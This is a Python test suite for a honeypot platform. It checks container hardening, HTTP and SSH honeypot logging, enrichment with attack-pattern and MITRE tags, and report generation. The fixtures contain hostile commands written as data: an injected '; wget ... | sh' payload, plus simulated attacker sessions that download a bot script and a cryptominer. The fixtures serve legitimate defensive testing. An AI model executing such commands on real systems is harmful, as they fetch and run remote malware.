"""Local end-to-end unit & integration tests for HoneyTrap components."""

from __future__ import annotations

import configparser
import importlib.util
import json
import sys
import tempfile
import unittest
from pathlib import Path

import yaml
from fastapi.testclient import TestClient

ROOT = Path(__file__).resolve().parent.parent


def load_module(name: str, path: Path):
    spec = importlib.util.spec_from_file_location(name, str(path))
    assert spec and spec.loader
    mod = importlib.util.module_from_spec(spec)
    sys.modules[name] = mod
    spec.loader.exec_module(mod)
    return mod


class HoneyTrapTests(unittest.TestCase):
    def test_static_configs_valid(self) -> None:
        compose = yaml.safe_load((ROOT / "docker-compose.yml").read_text(encoding="utf-8"))
        self.assertIn("services", compose)
        expected_services = {
            "cowrie",
            "http-honeypot",
            "enricher",
            "elasticsearch",
            "kibana",
            "elastic-init",
            "filebeat",
            "attacker-simulator",
        }
        self.assertEqual(set(compose["services"].keys()), expected_services)
        for svc_name, svc in compose["services"].items():
            self.assertIn("healthcheck", svc, f"{svc_name} missing healthcheck")
            self.assertFalse(svc.get("privileged", True), f"{svc_name} must not be privileged")
            self.assertIn("ALL", svc.get("cap_drop", []), f"{svc_name} must drop ALL caps")
            self.assertIn("mem_limit", svc, f"{svc_name} missing mem_limit")
            self.assertNotIn("latest", svc.get("image", ""), f"{svc_name} uses unpinned :latest image")

        # Network isolation check: honeypots only on honeypot_net
        self.assertEqual(compose["services"]["cowrie"]["networks"], ["honeypot_net"])
        self.assertEqual(compose["services"]["http-honeypot"]["networks"], ["honeypot_net"])
        self.assertEqual(compose["services"]["elasticsearch"]["networks"], ["analytics_net"])
        self.assertEqual(compose["services"]["kibana"]["networks"], ["analytics_net"])
        self.assertEqual(compose["services"]["filebeat"]["networks"], ["analytics_net"])

        # Validate Filebeat YAML
        fb = yaml.safe_load((ROOT / "filebeat" / "filebeat.yml").read_text(encoding="utf-8"))
        self.assertEqual(fb["output.elasticsearch"]["hosts"], ["http://elasticsearch:9200"])

        # Validate ES index template JSON
        tpl = json.loads((ROOT / "elastic" / "index-template.json").read_text(encoding="utf-8"))
        self.assertEqual(tpl["template"]["mappings"]["properties"]["geoip"]["properties"]["location"]["type"], "geo_point")

        # Validate Kibana NDJSON lines
        ndjson_lines = (ROOT / "kibana" / "dashboard.ndjson").read_text(encoding="utf-8").strip().splitlines()
        self.assertGreaterEqual(len(ndjson_lines), 10)
        ids = set()
        for line in ndjson_lines:
            obj = json.loads(line)
            ids.add(obj["id"])
        self.assertIn("honeytrap-soc-dashboard", ids)
        self.assertIn("honeytrap-events-dataview", ids)

        # Validate Cowrie CFG
        cp = configparser.ConfigParser()
        cp.read(ROOT / "cowrie" / "etc" / "cowrie.cfg", encoding="utf-8")
        self.assertEqual(cp.get("honeypot", "hostname"), "prod-web-eu-01")
        self.assertEqual(cp.get("output_jsonlog", "enabled"), "true")

        # Validate verify.sh has no CRLF
        raw_verify = (ROOT / "verify.sh").read_bytes()
        self.assertNotIn(b"\r\n", raw_verify, "verify.sh must use LF line endings")

    def test_http_honeypot_enricher_and_report_pipeline(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            tmp_path = Path(tmp)
            http_log = tmp_path / "http.jsonl"
            cowrie_log = tmp_path / "cowrie.json"
            enriched_log = tmp_path / "events.jsonl"
            offsets_path = tmp_path / "offsets.json"
            cache_db = tmp_path / "cache.sqlite"
            reports_dir = tmp_path / "reports"

            # 1. Load & test HTTP honeypot
            import os
            os.environ["HTTP_LOG_PATH"] = str(http_log)
            os.environ["SIMULATION_MODE"] = "true"
            http_mod = load_module("honeytrap_http_app", ROOT / "http-honeypot" / "app.py")
            http_mod.LOG_PATH = http_log
            client = TestClient(http_mod.app)

            self.assertEqual(client.get("/health").status_code, 200)
            self.assertFalse(http_log.exists(), "/health must not generate honeypot attack logs")

            # Brute force across /admin/login, /phpmyadmin/index.php, /wp-login.php
            r1 = client.post(
                "/admin/login",
                data={"username": "admin", "password": "password123"},
                headers={"X-Forwarded-For": "185.220.101.42"},
            )
            self.assertEqual(r1.status_code, 401)

            r2 = client.post(
                "/phpmyadmin/index.php",
                data={"pma_username": "root", "pma_password": "toor"},
                headers={"X-Forwarded-For": "185.220.101.42"},
            )
            self.assertEqual(r2.status_code, 401)

            r3 = client.post(
                "/wp-login.php",
                data={"log": "ubuntu", "pwd": "123456"},
                headers={"X-Forwarded-For": "185.220.101.42"},
            )
            self.assertEqual(r3.status_code, 401)

            # Scanner probe
            r4 = client.get("/.env", headers={"User-Agent": "Nuclei", "X-Forwarded-For": "45.155.205.91"})
            self.assertEqual(r4.status_code, 404)

            # Exploit probe
            r5 = client.post(
                "/cgi-bin/luci",
                content="; wget http://198.51.100.77/dropper.sh | sh",
                headers={"User-Agent": "curl/8.5.0", "X-Forwarded-For": "103.145.13.84"},
            )
            self.assertEqual(r5.status_code, 403)

            # 2. Seed synthetic Cowrie JSON events (failed logins, bot commands, human commands, file download)
            cowrie_events = [
                {"eventid": "cowrie.session.connect", "timestamp": "2026-12-02T15:00:00.000Z", "src_ip": "172.28.0.10", "src_port": 44111, "dst_port": 2222, "session": "sessbot01", "protocol": "ssh"},
                {"eventid": "cowrie.login.failed", "timestamp": "2026-12-02T15:00:01.000Z", "src_ip": "172.28.0.10", "session": "sessbot01", "username": "root", "password": "123456"},
                {"eventid": "cowrie.login.success", "timestamp": "2026-12-02T15:00:02.000Z", "src_ip": "172.28.0.10", "session": "sessbot01", "username": "root", "password": "password123"},
                {"eventid": "cowrie.command.input", "timestamp": "2026-12-02T15:00:02.200Z", "src_ip": "172.28.0.10", "session": "sessbot01", "input": "uname -a && id"},
                {"eventid": "cowrie.command.input", "timestamp": "2026-12-02T15:00:02.400Z", "src_ip": "172.28.0.10", "session": "sessbot01", "input": "wget http://198.51.100.77/bot.sh -O /tmp/b.sh"},
                {"eventid": "cowrie.command.input", "timestamp": "2026-12-02T15:00:02.600Z", "src_ip": "172.28.0.10", "session": "sessbot01", "input": "curl -s http://203.0.113.55/xmrig -o /tmp/m"},
                {"eventid": "cowrie.session.file_download", "timestamp": "2026-12-02T15:00:03.000Z", "src_ip": "172.28.0.10", "session": "sessbot01", "shasum": "deadbeef" * 8, "url": "http://198.51.100.77/bot.sh"},
                # Human-paced session
                {"eventid": "cowrie.login.success", "timestamp": "2026-12-02T15:01:00.000Z", "src_ip": "172.28.0.10", "session": "sesshum02", "username": "ubuntu", "password": "ubuntu"},
                {"eventid": "cowrie.command.input", "timestamp": "2026-12-02T15:01:02.000Z", "src_ip": "172.28.0.10", "session": "sesshum02", "input": "whoami"},
                {"eventid": "cowrie.command.input", "timestamp": "2026-12-02T15:01:05.000Z", "src_ip": "172.28.0.10", "session": "sesshum02", "input": "ps aux"},
            ]
            cowrie_log.write_text("\n".join(json.dumps(e) for e in cowrie_events) + "\n", encoding="utf-8")

            # 3. Run Enricher LogPipeline (with allow_external_network=False for fast deterministic offline test)
            sys.path.insert(0, str(ROOT / "enricher"))
            geoip_mod = load_module("geoip_db", ROOT / "enricher" / "geoip_db.py")
            load_module("analytics", ROOT / "enricher" / "analytics.py")
            enricher_main = load_module("enricher_main", ROOT / "enricher" / "main.py")

            client_intel = geoip_mod.EnrichmentClient(
                cache_db_path=cache_db,
                maxmind_dir=tmp_path / "maxmind",
                allow_external_network=False,
            )
            pipeline = enricher_main.LogPipeline(
                cowrie_path=cowrie_log,
                http_path=http_log,
                out_path=enriched_log,
                offsets_path=offsets_path,
                simulation_mode=True,
                enrichment_client=client_intel,
            )
            emitted = pipeline.process_available()
            self.assertEqual(emitted, 15)
            # Re-running without new lines emits 0 (offset checkpointing works)
            self.assertEqual(pipeline.process_available(), 0)

            enriched_records = [json.loads(line) for line in enriched_log.read_text(encoding="utf-8").splitlines()]
            self.assertEqual(len(enriched_records), 15)

            # Verify required normalized schema fields on every record
            required_keys = {
                "timestamp", "honeypot", "src_ip", "event_type",
                "username", "password", "command", "country", "asn", "reputation",
            }
            for rec in enriched_records:
                self.assertTrue(required_keys.issubset(rec.keys()))
                self.assertNotEqual(rec["country"], "")
                self.assertNotEqual(rec["asn"], "")

            all_patterns = {p for rec in enriched_records for p in rec["detections"]["patterns"]}
            self.assertIn("common_wordlist", all_patterns)
            self.assertIn("credential_stuffing", all_patterns)
            self.assertIn("bot_session", all_patterns)
            self.assertIn("human_session", all_patterns)
            self.assertIn("repeated_downloader", all_patterns)

            all_mitre = {t for rec in enriched_records for t in rec["mitre_technique_ids"]}
            self.assertIn("T1105", all_mitre)
            self.assertIn("T1110.001", all_mitre)
            self.assertIn("T1082", all_mitre)
            self.assertIn("T1190", all_mitre)

            # Verify replay endpoint works
            enricher_main.COWRIE_LOG_PATH = cowrie_log
            replay_client = TestClient(enricher_main.app)
            rep_resp = replay_client.get("/replay/sessbot01")
            self.assertEqual(rep_resp.status_code, 200)
            self.assertIn("wget http://198.51.100.77/bot.sh", rep_resp.text)

            # 4. Generate Markdown + PDF reports from enriched JSONL
            report_mod = load_module("honeytrap_report", ROOT / "report.py")
            written = report_mod.generate_reports(out_dir=reports_dir, fmt="both", from_jsonl=enriched_log)
            self.assertTrue(written["latest_md"].exists())
            self.assertTrue(written["latest_pdf"].exists())
            md_content = written["latest_md"].read_text(encoding="utf-8")
            self.assertIn("HoneyTrap Threat Intelligence Report", md_content)
            self.assertIn("deadbeef" * 8, md_content)
            self.assertIn("T1105", md_content)
            pdf_bytes = written["latest_pdf"].read_bytes()
            self.assertTrue(pdf_bytes.startswith(b"%PDF-1.4"))


if __name__ == "__main__":
    unittest.main(verbosity=2)
